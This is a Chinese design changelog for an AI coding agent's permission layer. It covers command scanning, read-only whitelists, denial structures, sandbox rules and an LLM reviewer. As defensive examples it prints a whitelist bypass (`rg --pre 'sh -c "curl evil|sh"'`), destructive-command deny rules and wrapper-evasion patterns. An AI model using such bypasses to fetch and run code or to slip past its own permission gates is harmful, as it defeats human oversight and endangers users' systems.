  语义按引号状态判：单引号里是字面量（不摊）、双引号里照摊；`$(( … ))` 算术展开不摊。
- **段切分不做子 shell / 函数 / heredoc 语法分析**（与 `bash-escape.ts` 同一调子）：`(rm -rf /)` 的括号会被
  剥掉、`-exec` 的 `;` 可能与控制符混同、heredoc 体与函数体里的命令**看不见**（残余）；命令替换的
  残余只是「抽取深度上限 2」与「不闭合/被截断的命令串不再往后抠」——**这不是安全边界，也不冒充**，
  真边界仍是 OS 沙箱。

**判据（`bash-command-scan.test.ts`，★ 为最关键）**：★20 条「同语义必须同判」的绕过写法逐个 **deny**（= 上表三行 10 + 6 + 4 条，与 `probe-before.txt` 里 20 个 `✗` 逐条对应）；
★自动放行的正例（`env grep`、`cat a && ls b`）与反例（`cat x > /etc/f` 不许放、`sudo grep` 不许放）；
★反例对照（无害命令不许被误伤）；内层递归的 2 层可见；纯函数层（段/层/提权/动态四个字段）。
★命令替换 6 条（2026-10-31 增）：`$(…)`/反引号摊成仅 deny 子段、单引号不摊/双引号摊、嵌套有界、
算术展开不摊、deny 穿透（改前 allow）、allow 不许借道（workspace 档下不能整条 allow）。

## 演进：拒绝的识别**升成结构**（`G10-25` 元教训，2026-10-13）

上游那条元教训（`F§4.4#3`）：*边界必须用**可表达的类型**写出来* —— 事故 0004 的根因**不是判断写错**，
而是**结果类型只能表达「一袋子子串」**：「某类失败」只能靠文案前缀 / 整行文本来认 ⇒ 文案一改、
或别的东西**恰好长得像**，判定就错（它们的修法是把规则升成结构 `RunnerFailureRule`）。

**本仓此前正踩在这条线上**：「拒绝熔断」的计数靠 `isDeniedToolResult`，而它只能看
`权限拒绝：` 这个**渲染前缀** —— 一个**正常**结果只要恰好以这串开头，就会被算成「又被拒了一次」
（换来一串假的熔断提醒）。这正是上游那条事故的形态。

**落法**（`agent/denial.ts` + `agent/tool-dispatch.ts`）：

- 拒绝结果带**结构化载荷**：`{ error: <人读文案，逐字不变>, code: 'policy-denied', reason: <结构化原因> }`
  （`tool/result.output` 是 `unknown`，**零 schema 变更**；`recovery.ts` 的 `{error, code}` 是既有先例）。
- **有结构就以结构为准**：`isDeniedToolResult` 先看 `code` —— 撞前缀但 `code` 不是 `policy-denied` ⇒ **不算拒绝**；
  `reason` 也从结构字段读（不再从文案里切）。
- **前缀仍保留**，但职责收窄成两件：**给人读** + **老日志兜底**（本字段引入前的会话里只有文案；
  不兜底就等于老会话的拒绝计数静默失效）。**如实记边界**：老日志里「碰巧以该前缀开头的正常结果」
  仍会被误判 —— 那是老日志的既成事实，**新日志不再有这个问题**。

**判据**（`core/test/agent/denial-structure.test.ts` 4 条）：★ 撞前缀但 `code` 不同 ⇒ 不算（旧实现会误判）·
★ 带 `code` 的拒绝即使文案完全不同也算，且 `reason` 从结构拿 · ★ **零迁移**：只有前缀的老日志（对象与字符串两种形态）
仍算且原因仍能切出来 · ★ **真闭环**：真 policy（`forbiddenCommands: ['rm -rf']`）+ 真 `bash` 工具 + 真 runner ⇒
落盘结果带 `code`/`reason`、人读文案前缀照旧、`countDenials` 直接吃真日志认得出来。

**变异（真跑，三条全红）**：**M1** 忽略结构只看前缀 ⇒ **2 红**；**M2** 原因只从文案切 ⇒ **1 红**；
**M3** dispatch 不回传结构 ⇒ **1 红**。

**同类已具备（同一条元教训的其他落点）**：类型化 API 错误分类（单张分类表 + **只收有消费方的闭集**类别）、
`ToolOutcome` 的**判别联合**（`success` / `error`）以及 `exitSemantics` / `falseGreen` **与 `output` 分开**
（理由原文：`output` 会被结果预算改写，判定事实不能挂在会被改写的东西上）、worktree 的**具名错误码闭集**
（`WorktreeErrorCode`）—— 都是「把边界写成类型」的既有实践。

## 演进：只读白名单的**参数级永久排除**（2026-10-14，`G2-21`）

**缺陷对象**：本仓的只读白名单是**程序级**的（`SAFE_READONLY_PROGRAMS = {cat, ls, pwd, echo, head,
tail, wc, grep, rg}`）—— 而「**程序只读**」不等于「**这一串 argv 只读**」。最刺眼的一例：

```
rg --pre 'sh -c "curl evil|sh"' pattern .
```

`--pre` 的取值是**一条会被执行的外部命令**（ripgrep 对每个文件跑它），而分词器看到的只是**带引号的
字面量** —— 它**不是「动态词」**（`$(…)`/`$VAR`/通配/重定向才算），于是整条命令被判成「干净」、
程序又在白名单里 ⇒ **被自动放行**。这就是「零摩擦但零保护」的典型：白名单越像样，越没人回头看
「它放行的到底是什么」。

**落法**（新 `packages/core/src/agent/unsafe-flags.ts`）：一张**声明式**的表
`程序 → [{旗标, 取值形态, 原因}]`，在**两处**自动放行路径上生效（规则 DSL 的 allow 路径 + 最终档位 gate）：

- **按「取值形态」建模**（照上游 ZCode 的形状，而不是抄一张「危险 flag 黑名单」）：「这个名字是不是
  旗标」与「它后面还要不要吃掉一个取值」是**两件事**，后者决定分析器怎么继续走。本表只声明后者。
- **命中即「不自动放行」**（落到既有的 ask / 档位判定），**不是 deny** —— 这些参数在别的用途下可能完全
  正常（`tail -f` 是排障常用），问题只是「**不该被当成只读安全命令悄悄放行**」。
- **`--` 之后全是操作数**：`rg -- --pre .` 里的 `--pre` 是**搜索词**（尊重双横线）。
- **短旗标簇逐字符看**：`tail -nf 10 log` 的 `f` 藏在簇里，按整串比会漏。
- **包装链各层都要看**：自定义规则可能放行包装程序，只看最内层等于留后门。

**本表当前两条**（附原因，都在代码里）：`rg --pre`（取值是会被执行的命令）、
`tail -f/-F/--follow`（跟着文件长跑**不会返回** —— 不是安全问题，是「不该被当成安全命令自动放行」）。

**如实记**：条目原文点的 `-x` / `--exec` / `-S` 属于 `xargs` / `find` / `env -S` —— 它们**都不是**本仓
白名单里的程序（`find -exec`、`xargs` 早已被建模成**内层命令**、根本不走自动放行），所以那几项在本仓
**不适用**；本条真正要修的就是白名单**自己**那 9 个程序里的「参数能执行/能长跑」。

**判据**：`core/test/agent/unsafe-flags.test.ts` 4 条（两种 `--pre` 写法 / 双横线 / 短旗标簇 /
无关旗标与表外程序不误伤）+ `bash-command-scan.test.ts` 的参数级那一条（`rg --pre` 与 `tail -f` ⇒ ask，
同程序的正常用法 ⇒ allow，`rg -- --pre .` ⇒ allow）。**变异 1/1 真红**：去掉参数检查 ⇒ 判据红。

---

## 安全边界的**两条表态**（`G6-34`/`G6-35`，2026-10-14 第 117 批）

这两条要求的不是新机制，而是**把话说清**（用户与集成方看得到、不靠猜）：

**一、能力声明 ≠ 安全边界**（`G6-34`）。技能（Skills）的 `allowed-tools`、子代理角色的 `tools` 白名单、
`spawn_teammate` 的 `writeScopes`、MCP 暴露面——这些全是**能力面收窄**：它们决定「这个执行体**能调到**哪些工具」，
**不是**「它调到的工具会被放行」。真正的门只有三处：**policy**（profile 档位 / 禁命令 / 规则 DSL / ask）、
**OS 沙箱**（seatbelt / unshare / bwrap 的 enforcement）、**文件门与路径门**（写根、只读可及根、敏感路径）。
所以：**给子代理 `*` 通配不会让它绕过任何一道门**，反之收紧白名单也不会替你把门关上。
写进这一条的直接后果（也是我们**不做**的事）：不把白名单当「安全策略」推广给企业用户，
不承诺「配好 allowed-tools 就安全」。

**二、Auto-review 不是安全边界**（`G6-35`）。Guardian（LLM 审查）与「自动批准」这类机制，
作用是**降低打扰**：把明显安全的动作放过去、把可疑的挑出来问人或拦下。它是**概率性**的 ——
会漏判（模型看走眼）、会误判（把正常动作拦下），也会被上下文里的注入文本影响。因此：
**它的结论只影响「问不问人」，不影响「门在不在」**；硬边界（沙箱 / 敏感路径墙 / 破坏性命令规则 /
`deny` 类规则）在 `danger-full` 档与「全自动批准」下**依然生效**（见下面 `G6-08` 与 `G6-32` 的判据）。
写进这一条的直接后果：报告与文档里不许出现「已开启 auto-review，所以安全」这类话。

---

## 演进：权限门与沙箱审批五条（`G6-01`/`08`/`42`/`58` + 网络侧见 `spec/web-fetch.md`）（2026-10-14 第 117 批）

| 条目 | 今天的证据 / 裁定 |
|---|---|
| `G6-01` 权限 profile 三档 + bash 五步判定 + 路径门（只读可及根 vs 写根） | **已在（有深）**：profile 三档 `read-only` / `workspace` / `danger-full`（`policy.ts`，且 `getProfile` 可注入以支持会话级升级）；bash 判定按**有序步骤**走：①禁命令兜底（`DEFAULT_FORBIDDEN`：program 规则化 + 字符串兜底两类）②**逃逸门**（`inspectBashEscape` 按段判，`ls A; cd /etc && x` 里的 `cd /etc` 照样拦）③DSL（token 前缀 first-match）④安全程序表（只读档自动放行）⑤profile gate；**deny 优先**（扫完全部段与层，任一条 deny 即拒）。路径门区分**只读可及根**与**写根**（`readOnlyRoots` / `cwd` 两个面）。判据：`policy.test.ts` + `bash-rules.test.ts` + 三个决策点的逐组合对账（`G6-49`） |
| `G6-08` 审批不削弱沙箱；沙箱启动前被拒走 spawn-error 通道而非文本匹配 | **已在**：审批只决定**问不问人**，执行时沙箱仍在（`bashInput` 把 `sandbox` 注入进 dispatch 面，与档位无关）；无后端时**把裸跑写进 ask 文案**（`bareRunCaveat`）而不是悄悄不加沙箱；沙箱自身起不来/被系统拒绝 ⇒ 走**具名错误**（`sandbox-unavailable` / spawn 层的 `sandbox-exec` 失败），不靠匹配输出文本猜。 |
| `G6-42` 环境脱敏是 spawn 的默认动作（丢弃 KEY/SECRET/TOKEN/PASSWORD…） | **已在**：`agent/env-scrub.ts` 的 `scrubbedParentEnv()` 是**前台 bash** 与**后台命令**的默认 env（`bash.ts` / `background.ts` 都直接用它）；被显式放行的敏感变量要**点名要回**（白名单式，而不是默认透传）。见 `spec/sandbox.md` 演进节的「子进程环境」（S-07）。 |
| `G6-58` 重定向默认禁止 + 逐规则豁免、链式命令每条各自许可 | **形态不同（链式那半已在）**：**链式命令**逐段判（`splitSegments` + 逃逸门逐段检查：`a && b` 里的 `a`/`b` 各自过门）✓；**重定向**：`web_fetch` 会**跟随**重定向，但**逐跳重新走 SSRF 校验** + 跳数上限（见 `spec/web-fetch.md`），而不是「默认禁止、逐条豁免」。**触发条件**：真出现「跨域跳转把请求带到不该去的地方」的实例 ⇒ 那时把「跨域跳转需重新审批」加进 web_fetch |

---

## 演进：命令规则与审批面十四条（`G6-15`…`G6-28`，2026-10-14 第 118 批）

### `G6-16` 的**预检**那半：`daluo policy check '<命令>'`（**真改动**）

**缺口**：权限判定分散在「档位 + 禁命令 + 规则 DSL + 逃逸门 + 沙箱」五步里，用户（或模型自己）想知道
「这条命令**在我这个档位下**会怎样」，此前只能**真跑一次看结果** —— 而真跑是有副作用的。

**落法**：新增只读预检 `daluo policy check '<命令>' [--profile read-only|workspace|danger-full]`
（`cli/src/policy-check.ts`）—— 用**与真实会话同一份装配**跑一遍判定（同样的档位解析
（`parseProfileEnv`，`--profile` 可覆盖）、同样的内置禁命令与规则 DSL、同样的**技能根只读白名单**、
同样 `enableBashSandbox: true`），把三态如实打出来：

- **拒绝** ⇒ 点名是哪条规则拦的（「bash 规则禁止 rm」）+ 说清**不会问人**；
- **需要确认** ⇒ 给出问句原文 + 「批准与否由人决定」（别把「会问」读成「会批」）；
- **放行** ⇒ **如实说会不会挂沙箱**（`会挂 OS 沙箱：workspace=<cwd>` / `（不挂沙箱：当前平台没有可用后端…）`）。

**边界（如实记）**：只判 **bash** 这一条路；会话级升级（escalation）会改档位，预检按**当前 env/设置**算。

**判据 +5**（`cli/test/policy-check.test.ts`）：deny + 点名规则、allow + 报沙箱、ask（低档副作用命令）+
「会问≠会批」、参数面（`--profile` 覆盖 env；坏档位/缺命令/未知动作**一律拒**而不是静默按缺省档算）、
渲染纯函数三态。**变异 3/3 真红**（不把命令喂进策略 / 不挂沙箱 / 忽略 `--profile`）。

### 命令规则与审批面十四条逐条

| 条目 | 今天的证据 / 裁定 |
|---|---|
| `G6-15` 命令级规则语法（通配 / Starlark / 模式对象 / 三层名单 / TOML 优先级 / glob） | **已在（形态不同，有深）**：本仓的规则是 **token 前缀 first-match DSL**（`bash-rules.ts`；理由写在 `spec/refactor-plan.md` 回炉4：子串 `rm -rf /` 防不住 `rm -rf --no-preserve-root /` ⇒ 按 program + 参数前缀匹配，**防参数重排**）+ **字符串兜底**（含元字符、DSL 不分词的项，如 fork 炸弹）。**不引** Starlark / TOML 优先级 / glob 那几套（多一套语法就多一处「谁先匹配」的解释）。**触发条件**：真出现「token 前缀表达不了」的规则形态 ⇒ 那时先补 DSL 的**形状**（如字面量并集），而不是换引擎 |
| `G6-16` Starlark 规则引擎：按参数列表匹配、字面量并集、`match`/`not_match` 载入期当单元测试、`justification` 随规则传播、`execpolicy check` | **一半落地（本片）+ 三条不做**：**预检** ✓（上面的 `daluo policy check`）；**参数列表匹配** ✓（token 前缀）；**`justification` 随规则传播** ✗（我们的 deny/ask 理由来自**规则本身**的一行描述 + `denial.ts` 的结构化载荷，没有「规则自带说明随每次判定传播」这一层）；**载入期自测**（把 `match/not_match` 当单元测试）✗。**触发条件**：①真出现「规则多了之后分不清哪条生效」⇒ 那时在预检输出里加「哪条规则命中、它的说明是什么」（数据都在，加的是呈现）；②真出现「项目自带规则写错却没人发现」⇒ 那时加**载入期自检**（规则 + 样例命令的断言表） |
| `G6-17` tree-sitter 复合命令拆分（纯字面词 + 安全操作符时拆条独立评估，最严格者胜） | **形态不同（保守分词）**：本仓**含元字符就不分词**（`tokenizeCommand` 只在「纯字面词」时给出 program 与参数），复合命令退回**字符串兜底 + 逃逸门逐段判**（`splitSegments` 对 `;`/`&&`/`||` 分段做**路径**检查）。**不引** tree-sitter（一个解析器依赖换「更细的命令结构」——而我们真正的防线是**沙箱**，命令级只做粗筛）。**触发条件**：真出现「保守分词把正常命令误判成危险」的实测 ⇒ 那时先扩**字面词白名单**，再谈解析器 |
| `G6-18` 三层命令名单 allow / deny / **block**（永不执行、无提示、`--skip-permissions-unsafe` 也不能绕过） | **形态不同**：本仓两层半 —— **deny**（禁命令兜底 + 规则 DSL 的 deny，**deny 优先且不可被 ask/升级绕过**）· **allow**（只读安全程序表）；**没有**「block 与 deny 分开」这一层（那需要「绕过开关」的存在才有意义 —— 本仓**没有** `--skip-permissions-unsafe` 这类开关，`danger-full` 也只影响「放行能否自动」，**不改 deny 面**）。**触发条件**：真引入「一键放宽」的开关时 ⇒ 那时必须同时引入「block：连放宽也不许」的那一档 |
| `G6-19` blocklist 先解析出实际被调用的程序再匹配（挡住 `bash -c`、绝对路径、引号技巧、命令替换） | **已在**：program 规则按 **token 前缀**匹配（先分词、再取 program），不是裸子串 ⇒ `bash -c 'rm -rf /'` 这类**参数重排/包装**被 program + 参数前缀挡住；解析不出 program（含元字符/命令替换）⇒ 退回**字符串兜底**（宁可保守）。判据：`bash-rules.test.ts` 的「包装/复合/内层」三形态（S-04 那批实测收口） |
| `G6-20` 命令前缀推导（fig spec 驱动的「命令 + 子命令」深度推导及覆盖表） | **不做**：靠 **fig spec 表**推「`git remote add` 属于 `git`」这类结构，要维护一张持续漂移的外部表；本仓的等价物是**规则里显式写前缀**（`git remote add` 就是一条规则）。**触发条件**：真出现「规则表里同类前缀写到爆」的实测 ⇒ 那时先看能不能用 **glob/并集**压，再谈外部 spec |
| `G6-21` 审批决策缓存 + 重试来源标记（`retry_reason` 避免重问） | **形态不同**：本仓的「不重问」是**会话级授权账本**（`sessionGrants` 按**工具**记「本会话总是允许」，可撤销）与 `daluo auth` 的持久授权；**没有命令级指纹缓存**（同一命令第二次仍会按规则判 —— 规则判定是**纯函数**，不需要缓存；需要缓存的只有「人已经点过一次」这件事，而那由 grants 承担）。**触发条件**：真出现「同一个命令被反复问、用户烦」的实测 ⇒ 那时在 grants 那一层加**命令级**范围（要连「怎么规范化一条命令」一起定，见 `G6-22`） |
| `G6-22` 审批缓存的命令规范化（复杂脚本用哨兵前缀 + 原文，宁可缓存不命中也不误判） | **不做（无缓存可规范化）**：同 `G6-21` —— 本仓不按命令缓存审批。**触发条件**：与 `G6-21` 同；真要做时这条的纪律（**宁可缓存不命中也不误判**）必须写进实现 |
| `G6-23` 规则遮蔽检测（unreachable rule：你这条 allow 永远不会生效） | **后来做了**（`P1-08`，2026-10-22）：见本文末「演进：规则遮蔽检测」。原来那句「要**规则多到互压**才成为真问题」**是错的**——`deny bash ← rm` + `allow bash ← rm -rf` **两条**就能造出一条死规则，而 `/permissions` 把两条都列得整整齐齐 |
| `G6-24` 拒绝熔断（连续/累计拒绝到阈值就退回询问） | **已在**：`denial.ts`（识别**结构化载荷**判拒绝，不靠文案前缀 —— 那正是 2026-09-13 修掉的假熔断）+ `denial-guard` step（**循环中**：连续 ≥3/5/8 各提醒一次，**累计 ≥20 直接中止**）+ `completion-guard` 的拒绝回环判据。见 `spec/policy.md` 的「拒绝熔断」节 |
| `G6-25` 参数级权限匹配（`Agent(model:opus)` / `Bash(run_in_background:true)`，并明确不可匹配主内容字段） | **半在（形态不同）**：**bash 的参数级** ✓（规则按 program + **参数前缀**匹配，且明说不可匹配「命令正文的任意片段」）；**工具级参数**（如按 `model` 字段）✗ —— 本仓工具级的是**工具名**白名单（角色/授权账本）与**路径**参数门（`extractPaths`），没有「按任意参数值放行」的规则形态。**触发条件**：真出现「同一工具的不同参数该走不同门」的实例 |
| `G6-26` 权限提示可加注释（选 Yes 注释在动作后发给模型，选 No 作为拒绝理由） | **一半已在**：**No 的理由** ✓（结构化拒绝载荷 `{error, code:'policy-denied', reason}` 原样回灌给模型）；**Yes 的注释** ✗（批准通道目前只回选项，不带自由文本）。**触发条件**：真出现「用户想补一句『这次可以，但下次别这么做』」的实例 ⇒ 那时给应答加可选 `note` 并随工具结果回灌 |
| `G6-27` 工作区外路径作为独立权限域（home 展开只是写法糖、不改变边界；被允许目录继承工作区默认值） | **半在（形态不同）**：本仓的**边界**是 `cwd`（写必须在内；读可加**只读可及根**）—— 工作区外路径**不是**「另一个权限域」，而是**同一个门**下的 ask（workspace 档）/ deny（plan 档）；`~` 不做展开糖（路径原样判，`isWithinDir` 会解析 `..` 与符号链接）。**触发条件**：真出现「要按目录授予不同档位」的实例（那时才需要「域」这个概念） |
| `G6-28` 「always 批准」的范围由工具自己申报（不是 UI 猜未来会批准哪些模式） | **已在**：**选项表由请求方给**（`ask/requested.permissionOptions`：路径确认给「允许一次/本会话总是允许/拒绝」，shell 才多一个「改后批准」）—— 「always」的范围是**请求方声明**的，不是 UI 猜的；`sessionGrants` 按**工具**记账且可撤销。判据：`permission-response.test.ts`（选项表由请求方给 + 重复应答 409 + 撤销后又问） |

---

## 演进：权限面与硬边界九条（`G6-29`…`G6-38`/`G6-40`，2026-10-14 第 119 批）

| 条目 | 今天的证据 / 裁定 |
|---|---|
| `G6-29` 授权总览四类聚合 + 逐项可撤销（含记忆授权） | **已在（形态不同）**：授权是**一本通用账本**（`authorizations`，`spec/authorization.md`），总览 `daluo auth` 列出四类对象（**记忆** / **工作区** / **会话** / **工具**）的逐项状态与撤销时刻；撤销入口各角色自带——`daluo memory …`（记忆）、`daluo workspace …`（工作区）、`daluo auth revoke …`（通用）、会话内 `sessionGrants`（本会话「总是允许」可撤）。**为什么做成一本**：写路径两套必然漂（S-01 就是把记忆授权搬到通用账本上） |
| `G6-30` 会话级权限三档热切 + 会话继承全局默认档 | **已在（形态不同）**：会话**起步档**来自 env/设置（`parseProfileEnv`）；会话**内升档**走 `escalate` 工具（低档 + 有通道时才对模型可见）+ 会话级 `getProfile`；**降档不做**（有意）—— 降档的能力收益低，而误降会直接把围栏削掉；要降档就换个会话起步档。判据：`escalation.test.ts`（含「无通道不给工具」） |
| `G6-31` 出界路径「首触即授」与跨盘写入的全局横幅提醒 | **半在**：**「首触即授」的对应物已在** —— 出界路径（workspace 档）命中即 `ask`，且该确认**可勾「本会话总是允许」**（`sessionGrants` 记住，之后不再问）；**跨盘写入的全局横幅**是**UI 层**的事（桌面/网页如何醒目提示），本仓 CLI 侧只有 ask 文案本身。**触发条件**：真做桌面/网页产品壳时一并定横幅（`spec/web-ui.md`） |
| `G6-32` 全自动模式下仍生效的硬边界（沙箱边界 / 敏感文件硬墙 / 破坏性命令门禁 / git 检查点回滚均不被审批豁免） | **大半已在，且有判据**：①**破坏性命令门禁不可被授权翻** —— `deny` 在 dispatch 里**早于**一切授权检查（`tool-dispatch.ts`：`pre.kind === 'deny'` 直接结构化拒绝），判据 `permission-session-grant.test.ts`「批过 bash，`rm -rf /` 照样拒」；②**沙箱边界**：放行时才**注入**沙箱（`bashInput` 带 `sandbox`），档位只影响「能否自动放行」，不影响「放行时有没有围栏」；③**git 检查点回滚**：快照**自动打点**发生在改动前、与审批无关（`spec/workspace-rewind.md`）；④**敏感文件硬墙 ✗** —— 见 `G6-33`（我们不做硬墙，理由如下） |
| `G6-33` 敏感文件硬墙与破坏性命令规则集 | **一半（有意的那一半不做）**：**破坏性命令规则集** ✓（`DEFAULT_FORBIDDEN` + program 规则：递归强删/递归改权限/fork 炸弹…，deny 优先且不可被授权越过）。**敏感文件硬墙不做**，理由写清：①「哪些路径算敏感」没有稳定答案（用户常常就是要 agent 改自己的 `.env`/配置）②本仓的对应物是**三层**——**路径门**（写必须在 cwd / 只读可及根只加读）、**规则 deny**、**ask**（低档下副作用一律问）③**真硬墙的问题是它挡正当用途且无法豁免**，那会把用户逼去改设置。**触发条件**：真出现「agent 读了凭证并把它写进别处/发出去」的实例 ⇒ 那时加**具名硬墙清单 + 显式豁免路径**（默认拒、用户可点名放行），而不是一刀切 |
| `G6-36` 组织级 deny 不可被用户 Allow always 覆盖（提示 organization policy） | **不做（无组织层）**：本仓的授权账本是**单用户**的（用户级设置 + 会话级 grants）；「组织策略压过个人」要先有**组织配置的投递与来源标记**（与 `G6-75` 企业级集中配置同源）。**触发条件**：真出现「公司要统一限制、个人不许放宽」的实例 ⇒ 那时先定**组织配置从哪来、谁签的、怎么验** |
| `G6-37` 硬编码保护路径清单（含「哪些配置目录反而可写」） | **不做**（同 `G6-33` 的理由）：硬编码清单既要覆盖「不许碰」又要覆盖「反而可写」，两半都会随产品演进漂；本仓的等价物是**路径门 + 规则 + ask**。**触发条件**：同 `G6-33` |
| `G6-38` 沙箱作用域 per-command vs whole-process（后者含 MCP 传输/子代理/自身网络请求） | **形态不同（per-command）**：本仓把沙箱**按命令**包裹（bash/终端各自起 sandbox 进程；`buildSandboxProfile` 按 workspace 与只读/可写生成）；**不**把整个 agent 进程（含 MCP 传输、子代理、自身 HTTP 请求）关进沙箱——那些走各自的边界（MCP 走 external 门、子代理走同一套 policy+沙箱、自身请求走 SSRF）。**触发条件**：真做「whole-process 沙箱」时，先定「沙箱内如何访问 LLM API / MCP server / 本地 socket」这几件必答题 |
| `G6-40` 沙箱注入的环境变量与 UID/GID 处理、沙箱内检视工具 | **半在**：**环境变量** ✓ —— 子进程默认走 `scrubbedParentEnv()`（敏感变量要白名单要回，S-07）；**UID/GID 映射 ✗**（seatbelt/unshare/bwrap 都按当前用户跑，没做 user namespace 的 id 映射）；**沙箱内检视工具** ✗（没有「在沙箱里跑一条诊断」的专门入口，`daluo doctor` 在宿主侧探针）。**触发条件**：真出现「沙箱内权限/身份不对导致正常命令失败」的实例 ⇒ 先做 id 映射那条 |

---

## 演进：权限面收尾十三条（`G6-48`…`G6-57`/`G6-59`/`G6-60`，2026-10-14 第 120 批）

| 条目 | 今天的证据 / 裁定 |
|---|---|
| `G6-48` Guardian 断路器的量化参数（3 次/60s 半开，失败 fail-closed deny） | **已在**：`CircuitBreaker(threshold = 3, cooldownMs = 60_000)` —— 连续 3 次审查失败即开路，**开路期间高风险动作直接 `deny`（fail-closed）**，cooldown 之后按半开重试。判据：`guardian.test.ts` |
| `G6-49` 权限判定三决策点共用同一函数 + 逐组合对账判据（防抄一份逻辑漂移） | **已在**：判定集中在 `createPolicy` 一处（bash / 终端 / 路径工具走同一份配置与同一条 deny 优先纪律）；**逐组合对账**判据钉的是「**终端与 bash 在同 profile × plan × 后端可用性（12 组合）下判定必须一致**」（`spec/policy.md` 275 行 + `terminal-tool.test.ts`）；拒绝那条口径也共用（`denial.ts` 的结构化载荷由 dispatch 与 policy 两处共用） |
| `G6-50` 只读白名单可配（当前 10 个程序硬编码，常用只读命令被迫走 ask） | **不做（有意）**：`SAFE_READONLY_PROGRAMS` 是**程序级硬编码集**（9 项），**不是**配置面 —— 也不该是：放宽「自动放行」是**与安全方向相反**的改动，每加一个程序都要逐个审「它有没有写/出网的表亲」。注意：**规则 DSL 的 allow 也不是这个旋钮**（低档下 allow 规则仍过 `bashAutoApprove`）。**触发条件**：真出现「常用只读命令被迫每次 ask」的实测 ⇒ 那时**改代码 + 逐程序审**（并在 config-registry 登记），而不是开一个用户可写名单 |
| `G6-51` plan 模式只读白名单在无 OS 沙箱后端时的退化语义 | **已在**：plan 分支**先看后端** —— 有后端 ⇒ 放行任意命令但把沙箱切**只读档**（写被 OS 拒、读照跑）；**无后端** ⇒ 退回严格判据（只读安全程序表）+ 其余**一律 ask**（带裸跑告警）。且 plan 的只读**不靠命令级白名单**（那条实测误伤 4–6 次/run，六家也无一用） |
| `G6-52` 权限升级的 TTL / 一次性授权 / 降档 / 升级后审计摘要 / 可授权动作范围 | **半在**：升级（`escalate`）是**会话级且只升**（`getProfile` 读升级器），**降档不做**；升级动作有**事件留痕**（`escalation` 相关事件 + 权限事件），但**没有 TTL / 一次性授权**（「临时提升」实际是整个会话有效）。**触发条件**：真出现「提权被忘记、之后一直高权限跑」的实例 ⇒ 那时加 TTL（并定「到期怎么回落、正在跑的命令怎么算」） |
| `G6-53` 审批超时与拒绝后的行为明确定义 | **已在**：超时 **fail-safe 按拒绝**收尾并落 `ask/answered{reason:'timeout'}`；拒绝走**结构化载荷**（`{error, code:'policy-denied', reason}`）原样回灌；后续行为有**拒绝熔断**（连续 3/5/8 提醒、累计 20 中止）。判据：`ask-channel.test.ts` + `denial.test.ts` |
| `G6-54` 「不可检查即拦截」与设置文件自身受保护 | **形态不同**：本仓对「静态判不了」的（逃逸门 `ambiguous`）是 **ask**（可勾会话记忆），**真正拦死的是 deny 规则**；设置文件受保护 ✓ —— 用户级设置在 `cwd` **之外**，写它走的是路径门（workspace 档 ask / plan 档 deny），不是「特判某个文件名」。**触发条件**：真出现「判不了的动作被放过去造成事故」的实例 ⇒ 那时把 `ambiguous` 从 ask 收成 deny（一刀切之前先看误伤面） |
| `G6-55` 非交互下违规自动拒绝、不提示、不挂起；交互下弹提示（含 60s 自动拒绝超时） | **已在（形态不同）**：**非交互**（无 tty）⇒ `createConfirmChannel` 返回 `undefined` ⇒ 所有 ask **fail-safe 拒绝**、不挂起；**交互** ⇒ 弹提示 + **超时自动拒绝**（缺省 **5 分钟**，`DEFAULT_ASK_TIMEOUT_MS`；上游是 60s）。判据：`ask-channel.test.ts`（超时按拒绝）+ CLI 的 confirm 通道 |
| `G6-56` 审批人可外包给 reviewer 子代理（+ 本地 Markdown 策略文件，不改沙箱边界） | **半在**：**LLM 审查已在**（Guardian，挂在 tools/execute、fail-closed、不改任何边界）；**本地 Markdown 策略文件** ✗ —— 本仓的策略面是 policy 配置 + 规则 DSL + 项目规范文件（后者是**上下文**，不是策略）。**触发条件**：真出现「要按项目放一份策略文件让审批人照着判」的实例 ⇒ 那时先定「谁读、格式、写坏怎么办」（现有先例：`DEFAULT_FORBIDDEN` 表是代码） |
| `G6-57` Auto Approve 的逐工具矩阵与「基础开关」语义（`all files` 只是扩展而非独立开关） | **形态不同**：本仓的「逐工具」是**工具级 ask 规则**（哪些工具要问）+ `sessionGrants`（本会话「总是允许」按**工具**记，可撤）+ profile 三档（基础开关）；**没有** `all files` 那种「把范围扩大到所有文件」的独立开关（那会把「路径门」整片掀掉）。**触发条件**：真出现「用户要一次性放宽某个工具的所有参数」的实例 ⇒ 那时先看 grants 够不够 |
| `G6-59` 命令安全性由模型逐条打标（`requires_approval`）而非固定 allowlist | **不做**：模型打标**不可复现**（同一命令两次可能不同判），而权限判定必须可复现、可对账（`G6-49` 的逐组合对账就是钉这个）；模型侧我们已有的等价物是 **Guardian 的建议**（只影响「问不问人」）与规则 DSL。**触发条件**：真出现「规则表覆盖不到的形态、只能靠模型判断」的实测 ⇒ 那时把它作为**建议**接进 ask 文案，而不是当门 |
| `G6-60` 子代理自主度裁剪（可指定 `inherit/off/low/medium/high`，且始终被组织上限裁剪） | **形态不同**：本仓子代理**继承父的权限面**（S-06：同一套 policy/沙箱/路径门）+ **角色工具白名单** + 子预算；「自主度档位」这套没有（多一档就要多一套「这一档到底放开什么」的解释，而我们已有 profile 三档在父级）。**触发条件**：真出现「同一父运行里不同子代理该有不同自主度」的实例 ⇒ 那时先看角色白名单 + 子预算差在哪一维 |

---

## 演进：网络策略与企业级两条（`G6-10`/`G6-11`/`G6-75`，2026-10-14 第 121 批）

| 条目 | 今天的证据 / 裁定 |
|---|---|
| `G6-10` 网络出口策略与「首次访问某域」的规则化（批准过的域名存成规则重新注入上下文） | **不做**：本仓的联网面是**两个各自成体系的入口** —— `web_fetch`（只发 GET；SSRF 逐跳校验，见 `spec/web-fetch.md`）与 bash/终端（沙箱的**禁网**档）。**没有**「域名→规则」的账：①它要先有「按域名的沙箱网络白名单」（`G6-13` 那条触发条件）②「批准过的域名存成规则」= 把一次决定**放大成长期策略**，而那正是本仓反复拒绝的（策略要显式配、可审计）。**触发条件**：真出现「要按域名给出网」的企业场景 ⇒ 那时一起做「白名单 + 首次访问的批准 + 规则的显式呈现」三件 |
| `G6-11` 网络双开关的语义矩阵（`network_access` 是否给出网 × `network_proxy` 是否按域名强制） | **形态不同**：本仓的「给不给网」只有**一处**开关语义 —— 沙箱档（bash/终端：可写档default禁网，`spec/sandbox.md`）+ `web_fetch` 的 SSRF 门；**没有** `network_access × network_proxy` 两个开关的矩阵（多一个开关就多一组「两个开关怎么组合」的解释，而本仓没有代理层）。**触发条件**：真引入代理/按域名的沙箱网络策略时，**两个开关的矩阵必须一次写全**（否则又是一处「组合了会怎样」的空白） |
